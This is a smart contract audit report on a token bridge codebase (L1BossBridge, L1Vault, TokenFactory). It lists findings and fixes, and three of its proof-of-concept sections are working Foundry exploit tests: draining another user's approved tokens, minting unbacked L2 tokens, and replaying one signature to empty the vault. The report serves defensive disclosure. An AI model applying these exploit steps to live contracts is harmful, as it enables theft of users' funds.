### [H-1] `TokenFactory::deployToken` deploys contracts from raw bytecode with `create`, which can never work on ZKsync Era, so token creation is dead on one of the two deployment targets

**Description::**
`deployToken` deploys whatever bytes it is handed using the `create` opcode inside an assembly block:

```javascript
function deployToken(string memory symbol, bytes memory contractBytecode) public onlyOwner returns (address addr) {
    assembly {
        addr := create(0, add(contractBytecode, 0x20), mload(contractBytecode))
    }
    s_tokenToAddress[symbol] = addr;
    emit TokenDeployed(symbol, addr);
}
```

The client deploys `TokenFactory` on both Ethereum Mainnet and ZKsync Era. On EraVM the operator must know the contract's code before deployment: a deployment passes the **bytecode hash** to the `ContractDeployer` system contract, and the bytecode itself has to be supplied in the `factory_deps` field of the EIP-712 transaction. Bytecode handed in as a runtime argument is unknown when the transaction is submitted, so it cannot be deployed. The zkSync docs use this exact snippet as their example of code that "will never work".

**Impact::**
`deployToken` cannot succeed on ZKsync Era, so the factory's only functionality fails on one of the two chains it is deployed to. No token can be created on L2 through it and `TokenDeployed` never fires there, while the identical call works on Ethereum Mainnet, which is exactly what makes it easy to miss before deployment.

**Proof of Concept::**
No test is needed, the official zkSync documentation uses this same code as its example.

- [EVM instructions](https://docs.zksync.io/zksync-protocol/era-vm/differences/evm-instructions): *"using `create`/`create2` in assembly blocks is unsafe, because the compiler will most likely silently produce broken bytecode... For instance, the following code will never work because contracts cannot be deployed on EraVM using any kind of bytecode:"* followed by `addr := create(0, add(bytecode, 0x20), mload(bytecode))`.
- [Contract deployment](https://docs.zksync.io/zksync-protocol/era-vm/differences/contract-deployment): *"the operator must be aware of the contract's code before deployment"*, and deployment calls the `ContractDeployer` with the **hash** of the contract while the bytecode is published through `factory_deps`.

**Recommended Solution::**
1. Stop accepting arbitrary bytecode and deploy a known contract type with constructor arguments, so the compiler knows the creation code and the zkSync tooling can put it in `factory_deps`:

```diff
-    function deployToken(string memory symbol, bytes memory contractBytecode) public onlyOwner returns (address addr) {
-        assembly {
-            addr := create(0, add(contractBytecode, 0x20), mload(contractBytecode))
-        }
+    function deployToken(string memory symbol, string memory name, uint256 initialSupply) public onlyOwner returns (address addr) {
+        L1Token token = new L1Token(name, symbol, initialSupply);
+        addr = address(token);
         s_tokenToAddress[symbol] = addr;
         emit TokenDeployed(symbol, addr);
     }
```
`L1Token` would take `name`, `symbol` and `initialSupply` in its constructor so the factory can still create differently named tokens with different supplies.

2. If arbitrary bytecode really is a requirement, it has to go through the zkSync deployment path: publish the bytecode in `factory_deps` and deploy via the `ContractDeployer` system contract using its bytecode hash, which the `hardhat-zksync` / `zksync-ethers` tooling handles. Do not just swap `create` for `create2`, the same docs page says `create2` in assembly is unsafe too.

3. If neither is acceptable, deploy `TokenFactory` only on Ethereum Mainnet and remove ZKsync Era from its deployment targets.
___
### [H-2] `L1BossBridge::depositTokensToL2` takes an arbitrary `from`, so anyone can deposit another user's approved tokens and mint them on L2 to themselves

**Description::**
`depositTokensToL2` pulls the tokens from the `from` argument and never compares it to the caller:

```javascript
function depositTokensToL2(address from, address l2Recipient, uint256 amount) external whenNotPaused {
    if (token.balanceOf(address(vault)) + amount > DEPOSIT_LIMIT) {
        revert L1BossBridge__DepositLimitReached();
    }
    token.safeTransferFrom(from, address(vault), amount);
    emit Deposit(from, l2Recipient, amount);
}
```

Because `from` is a parameter and `msg.sender` is never checked, any address can call the function with any other address as `from`. Every user who wants to deposit has to approve the bridge first, and that approval is the only thing the transfer needs, so the attacker's call succeeds without the victim's consent.

**Impact::**
Any user who has approved the bridge can have their whole balance moved into the vault and minted on L2 to an address the attacker chooses. The victim loses their tokens on L1 and receives nothing on L2, while the attacker pays no capital and only gas. In the PoC the victim approves, the attacker calls `depositTokensToL2(user, attacker, balance)` and walks away with the entire balance minted to itself on L2.

**Proof of Concept::**
Check the `test_CanExploitFundsOfOtherUsers_AUDIT` test in the `L1TokenBridge.t.sol` file:
<details>
<summary>Here's the full code</summary>

```javascript
    /**
     * @notice Proves that any address can deposit another user's approved tokens and have them minted to itself on L2.
     * @dev The victim approves the bridge, then the attacker calls `depositTokensToL2` with `from = user` and
     *      `l2Recipient = attacker`. The tokens leave the user and land in the vault, and the `Deposit` event credits
     *      the attacker on L2, because the bridge never checks that `from == msg.sender`.
     */
    function test_CanExploitFundsOfOtherUsers_AUDIT() public {
        vm.prank(user);
        token.approve(address(tokenBridge), type(uint256).max);
        uint256 depositAmount = token.balanceOf(user);

        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        vm.expectEmit(address(tokenBridge));
        emit Deposit(user, attacker, depositAmount);

        tokenBridge.depositTokensToL2(user, attacker, depositAmount);

        assertEq(token.balanceOf(user), 0);
        assertEq(token.balanceOf(address(vault)), depositAmount);
        vm.stopPrank();
    }
```

</details>
You can run it via

```bash
forge test --mt test_CanExploitFundsOfOtherUsers_AUDIT -vv
```
and you will see something like this:

```text
[PASS] test_CanExploitFundsOfOtherUsers_AUDIT() (gas: 165301)
```
The victim's balance ends at `0`, the vault holds the full `depositAmount`, and the emitted `Deposit(user, attacker, depositAmount)` is what mints the same amount to the attacker on L2.

**Recommended Solution::**
1. Drop the `from` parameter and always transfer from the caller, which is the fix a public review of this codebase also recommends (restrict deposits so tokens are transferred only from `msg.sender`):

```diff
-    function depositTokensToL2(address from, address l2Recipient, uint256 amount) external whenNotPaused {
+    function depositTokensToL2(address l2Recipient, uint256 amount) external whenNotPaused {
         if (token.balanceOf(address(vault)) + amount > DEPOSIT_LIMIT) {
             revert L1BossBridge__DepositLimitReached();
         }
-        token.safeTransferFrom(from, address(vault), amount);
-        emit Deposit(from, l2Recipient, amount);
+        token.safeTransferFrom(msg.sender, address(vault), amount);
+        emit Deposit(msg.sender, l2Recipient, amount);
     }
```

2. If depositing on behalf of another address is a real requirement, keep `from` but require proof of consent, either `require(from == msg.sender)` or a signed authorization from `from` bound to this chain and a nonce.

3. Remember this changes the event signature and the ABI, so the off-chain relayer that parses `Deposit` has to be updated in the same release.
___
### [H-3] `L1BossBridge::depositTokensToL2` accepts `from = address(vault)`, and because the vault approved the bridge, it self-transfers and mints unlimited tokens on L2

**Description::**
The vault approves the bridge for an unlimited amount in the bridge constructor, so the bridge can move tokens out of the vault for withdrawals:

```javascript
vault = new L1Vault(token);
vault.approveTo(address(this), type(uint256).max);
```

`depositTokensToL2` does not check who `from` is, so `from` can be the vault itself:

```javascript
token.safeTransferFrom(from, address(vault), amount);
emit Deposit(from, l2Recipient, amount);
```

With `from = address(vault)`, the transfer is `vault -> vault`: the allowance exists, the call succeeds, and the vault's balance does not change. The `Deposit` event still fires, so the off-chain relayer mints `amount` on L2 to `l2Recipient`. The deposit limit check reads the vault balance, which never changes on a self-transfer, so the same call can be repeated forever.

**Impact::**
Unlimited free minting on L2 with zero L1 cost. Each call mints `amount` to the attacker on L2 while the vault balance stays the same, so the L2 supply becomes unbacked and the bridge is insolvent from the L2 side. The attacker can loop it as many times as they want, the PoC does six calls for illustration.

**Proof of Concept::**
Check the `test_InfiniteMintFromVault_AUDIT` test in the `L1TokenBridge.t.sol` file:
<details>
<summary>Here's the full code</summary>

```javascript
    /**
     * @notice Proves that the vault's own tokens can be "deposited" by anyone, minting unlimited tokens on L2.
     * @dev The vault approved the bridge in its constructor, so `from = address(vault)` passes the allowance check.
     *      `transferFrom(vault, vault, amount)` is a self-transfer, so no tokens move, but the `Deposit` event still
     *      fires: repeating the call mints `vaultBalance` to the attacker on L2 every single time.
     */
    function test_InfiniteMintFromVault_AUDIT() public {
        address attacker = makeAddr("attacker");
        uint256 vaultBalance = 500 ether;

        deal(address(token), address(vault), vaultBalance);
        vm.startPrank(attacker);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(address(vault), attacker, vaultBalance);
        tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalance);

        vm.stopPrank();
    }
```

</details>
You can run it via

```bash
forge test --mt test_InfiniteMintFromVault_AUDIT -vv
```
and you will see something like this:

```text
[PASS] test_InfiniteMintFromVault_AUDIT() (gas: 475352)
```
Every one of the six calls emits `Deposit(vault, attacker, 500e18)`, so the relayer mints `500e18` to the attacker six times while the vault balance never moves.

**Recommended Solution::**
1. The `msg.sender` fix from `H-2` removes the whole class of problem, because the caller can never be the vault:

```diff
-        token.safeTransferFrom(from, address(vault), amount);
+        token.safeTransferFrom(msg.sender, address(vault), amount);
```

2. If `from` has to stay, explicitly reject the vault and any address the protocol controls:

```diff
+        if (from == address(vault)) {
+            revert L1BossBridge__InvalidFrom();
+        }
         token.safeTransferFrom(from, address(vault), amount);
```

3. Stop giving the bridge a blanket approval over the vault. The vault only approves in the constructor with `type(uint256).max`, which is what lets the bridge move any amount at any time. Approving per withdrawal (or moving the transfer logic into the vault behind a signed order) means a self-transfer can never be mistaken for a real deposit.
___
### [H-4] `L1BossBridge::sendToL1` verifies a signature but never marks it used, so one signed withdrawal can be replayed to drain the vault

**Description::**
`withdrawTokensToL1` builds the withdrawal message and `sendToL1` verifies it:

```javascript
function withdrawTokensToL1(address to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external {
    sendToL1(
        v, r, s,
        abi.encode(
            address(token),
            0,
            abi.encodeCall(IERC20.transferFrom, (address(vault), to, amount))
        )
    );
}
```

```javascript
function sendToL1(uint8 v, bytes32 r, bytes32 s, bytes memory message) public nonReentrant whenNotPaused {
    address signer = ECDSA.recover(MessageHashUtils.toEthSignedMessageHash(keccak256(message)), v, r, s);
    if (!signers[signer]) {
        revert L1BossBridge__Unauthorized();
    }
    ...
}
```

The signed message contains no nonce, no chain id and no deadline, and the contract keeps no record of which signatures were already used. A valid signature is therefore valid forever and as many times as it is submitted.

**Impact::**
The operator only signs one withdrawal, but the same `v, r, s` can be submitted in a loop. Each replay moves `amount` from the vault to `to`, so one small approved withdrawal drains the entire vault. In the PoC the operator signs a single `100e18` withdrawal and the loop withdraws until the vault is empty, giving the attacker the full `1100e18`.

**Proof of Concept::**
Check the `test_SignatureReplayAttack_AUDIT` test in the `L1TokenBridge.t.sol` file:
<details>
<summary>Here's the full code</summary>

```javascript
    /**
     * @notice Proves that a single signed withdrawal can be replayed to drain the whole vault.
     * @dev The operator signs one `transferFrom(vault, attacker, amount)` message, and nothing marks that signature
     *      as used, so the same `v, r, s` is submitted in a loop until the vault is empty and the attacker keeps it all.
     */
    function test_SignatureReplayAttack_AUDIT() public {
        uint256 vaultInitialbalance = 1000e18;
        uint256 attackerInitialBalance = 100e18;
        address attacker = makeAddr("attacker");

        deal(address(token), address(vault), vaultInitialbalance);
        deal(address(token), attacker, attackerInitialBalance);

        // An attacker deposits tokens to L2
        vm.startPrank(attacker);
        token.approve(address(tokenBridge), type(uint256).max);
        tokenBridge.depositTokensToL2(
            attacker,
            attacker,
            attackerInitialBalance
        );

        // Signer/Operator is going to sign the withdrawal
        bytes memory message = abi.encode(
            address(token),
            0,
            abi.encodeCall(
                IERC20.transferFrom,
                (address(vault), attacker, attackerInitialBalance)
            )
        );

        // the operator signs once; vm.sign splits that signature into the v, r, s parts the bridge expects
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(
            operator.key,
            MessageHashUtils.toEthSignedMessageHash(keccak256(message))
        );

        while (token.balanceOf(address(vault)) > 0) {
            tokenBridge.withdrawTokensToL1(
                attacker,
                attackerInitialBalance,
                v,
                r,
                s
            );
        }
        assertEq(
            token.balanceOf(attacker),
            attackerInitialBalance + vaultInitialbalance
        );
        assertEq(token.balanceOf(address(vault)), 0);
    }
```

</details>
You can run it via

```bash
forge test --mt test_SignatureReplayAttack_AUDIT -vv
```
and you will see something like this:

```text
[PASS] test_SignatureReplayAttack_AUDIT() (gas: 1308206)
```
The loop keeps calling `withdrawTokensToL1` with the same `v, r, s` until the vault balance is `0`, and the attacker ends with `1100e18` from an operator signature that approved only `100e18`.

**Recommended Solution::**
1. Put a nonce inside the signed payload and consume it exactly once, either per signer or a global withdrawal nonce. A public review of this codebase recommends exactly this (nonces or one-time message tracking for withdrawals):

```diff
+    mapping(address signer => uint256 nonce) public nonces;
+    mapping(bytes32 digest => bool used) public usedDigests;
+
     function sendToL1(uint8 v, bytes32 r, bytes32 s, bytes memory message) public nonReentrant whenNotPaused {
         bytes32 digest = MessageHashUtils.toEthSignedMessageHash(keccak256(message));
         address signer = ECDSA.recover(digest, v, r, s);
         if (!signers[signer]) {
             revert L1BossBridge__Unauthorized();
         }
+        if (usedDigests[digest]) {
+            revert L1BossBridge__SignatureAlreadyUsed();
+        }
+        usedDigests[digest] = true;
         ...
     }
```

2. Bind the message to this chain and to a deadline, so a signature cannot be replayed on a fork or after it has expired. The cleanest way is EIP-712 typed data with the domain separator (`chainId`, verifying contract) and a `deadline` field in the struct, which is the standard approach for signature replay protection.

3. If a plain nonce is used instead of a digest map, bump the nonce after a successful send and include the caller's nonce in the signed struct, so an old signature can never match a future nonce.
___
### [I-1] `L1Token::INITIAL_SUPPLY` is a large numeric literal, it should be written in e-notation

**Description::**
The initial supply is written as a full numeric literal, and the mint then multiplies it by the decimals:

```javascript
uint256 private constant INITIAL_SUPPLY = 1_000_000;
...
_mint(msg.sender, INITIAL_SUPPLY * 10 ** decimals());
```

Large literals are easy to miscount by a zero and harder to read at a glance. Aderyn reports this as `large-numeric-literal` (`L-2`).

**Recommended Solution::**
1. Use e-notation for the constant:

```diff
-    uint256 private constant INITIAL_SUPPLY = 1_000_000;
+    uint256 private constant INITIAL_SUPPLY = 1e6;
```

2. The mint stays correct once the constant reads `1e6`, so no other change is needed there.
___
### [I-2] `L1Vault` stores the token address with no zero address check, a misconfiguration is only caught at first use

**Description::**
The constructor assigns the token address directly, with no validation:

```javascript
constructor(IERC20 _token) Ownable(msg.sender) {
    token = _token;
}
```

A zero address is accepted at deployment and can never be corrected, so every later `approveTo` and every transfer through the vault fails only when it is first used. This is already covered by the client's Known Issues, which say zero address checks and input validation are skipped on purpose to save gas, so it is logged here as acknowledged rather than as a new bug. Aderyn reports it as `address-state-variable-set-without-checks` (`L-5`).

**Recommended Solution::**
1. Validate once at deployment, where it costs a single check for the lifetime of the contract:

```diff
     constructor(IERC20 _token) Ownable(msg.sender) {
+        if (address(_token) == address(0)) {
+            revert L1Vault__ZeroAddress();
+        }
         token = _token;
     }
```

2. Since the team already lists this as a known issue, the alternative is to keep the code as it is and record the acknowledgment in the report instead.
___
### [I-3] `L1BossBridge::DEPOSIT_LIMIT` is never changed after deployment, it should be `constant`

**Description::**
The limit is declared as a mutable state variable with an initial value:

```javascript
uint256 public DEPOSIT_LIMIT = 100_000 ether;
```

Nothing in the contract ever writes to it again, so it occupies a storage slot and costs a `SLOAD` on every deposit for a value that can never change. Aderyn reports this as `state-variable-could-be-constant` (`L-6`).

**Recommended Solution::**
1. Make it a constant:

```diff
-    uint256 public DEPOSIT_LIMIT = 100_000 ether;
+    uint256 public constant DEPOSIT_LIMIT = 100_000 ether;
```

2. If the limit is meant to be adjustable later, that is a product decision: add an `onlyOwner` setter with an event and an upper bound instead of leaving the variable silently mutable.
___
### [I-4] `L1BossBridge::depositTokensToL2` emits `Deposit` after the external call, so the event ordering violates CEI

**Description::**
The function transfers the tokens first and emits the event afterwards:

```javascript
token.safeTransferFrom(from, address(vault), amount);
emit Deposit(from, l2Recipient, amount);
```

No state variable is written after the external call, so there is no reentrancy impact, and `L1Token` is a plain ERC20 with no transfer hooks. It is still a CEI ordering violation and makes any indexer that reacts to `Deposit` work with a state that has already changed. Slither reports it as `reentrancy-events`.

**Recommended Solution::**
1. Emit the event before the transfer, since both values are already known:

```diff
+        emit Deposit(from, l2Recipient, amount);
         token.safeTransferFrom(from, address(vault), amount);
-        emit Deposit(from, l2Recipient, amount);
```

2. This is a style/robustness change, not a vulnerability, so it can stay as it is if the team prefers the current ordering and documents why.
___
### [I-5] `L1BossBridge::sendToL1` accepts an unbounded `message`, so the caller can burn gas proportional to the input

**Description::**
`sendToL1` takes a `bytes message` with no length limit:

```javascript
function sendToL1(uint8 v, bytes32 r, bytes32 s, bytes memory message) public nonReentrant whenNotPaused {
    address signer = ECDSA.recover(MessageHashUtils.toEthSignedMessageHash(keccak256(message)), v, r, s);
    ...
}
```

`keccak256(message)`, `abi.decode` and the forwarded call all scale with the size of the input, so a caller can deliberately pass a huge payload and make the transaction expensive. The caller pays that gas themselves, which is why this is a self-DoS rather than an attack on the protocol or on other users.

**Recommended Solution::**
1. Cap the message length with a constant, so a malformed or oversized payload fails cheaply:

```diff
+    uint256 private constant MAX_MESSAGE_LENGTH = 4096;
+
     function sendToL1(uint8 v, bytes32 r, bytes32 s, bytes memory message) public nonReentrant whenNotPaused {
+        if (message.length > MAX_MESSAGE_LENGTH) {
+            revert L1BossBridge__MessageTooLong();
+        }
         address signer = ECDSA.recover(MessageHashUtils.toEthSignedMessageHash(keccak256(message)), v, r, s);
```

2. The related output-side issue is a return bomb: a malicious `target` can return a huge amount of data and make the caller pay to copy it. If the team wants to harden against that too, use `ExcessivelySafeCall` for the low-level call instead of a raw `target.call`, which also caps the returndata that gets copied.
___
### [I-6] `L1Vault::token` is set only in the constructor, it should be `immutable`

**Description::**
The token address is stored in a mutable state variable:

```javascript
IERC20 public token;

constructor(IERC20 _token) Ownable(msg.sender) {
    token = _token;
}
```

It is never written again, so every `approveTo` pays an `SLOAD` for a value that cannot change, and nothing prevents a future change from pointing the vault at a different token. Aderyn reports this as `state-variable-could-be-immutable` (`L-7`).

**Recommended Solution::**
1. Mark it `immutable`, so the value is baked into the bytecode and the getter reads from code instead of storage:

```diff
-    IERC20 public token;
+    IERC20 public immutable token;
```

2. The constructor assignment does not change, and this also makes it explicit to reviewers that the vault can never be re-pointed at another token.